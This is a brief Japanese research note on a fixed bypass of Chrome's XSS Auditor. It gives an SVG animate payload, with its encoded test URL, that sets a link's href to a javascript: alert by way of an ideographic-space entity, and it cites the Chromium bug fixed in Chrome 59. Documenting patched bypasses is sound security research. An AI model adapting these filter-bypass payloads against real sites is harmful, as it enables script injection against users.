塞がれたバイパスを参考までに掲載。

# XSS Auditor
## SVGアニメーションのvalues属性の利用(Chrome)

補足:

Chrome 59で修正。

参考URL:
* https://bugs.chromium.org/p/chromium/issues/detail?id=709365

https://vulnerabledoma.in/bypass/text?q=%3Csvg%3E%3Canimate%20href=%23x%20attributeName=href%20values=%26%23x3000%3Bjavascript:alert(1)%20/%3E%3Ca%20id=x%3E%3Crect%20width=100%20height=100%20/%3E%3C/a%3E
```html
<svg><animate href=#x attributeName=href values=&#x3000;javascript:alert(1) /><a id=x><rect width=100 height=100 /></a>
```

# IE/EdgeのXSSフィルター
WIP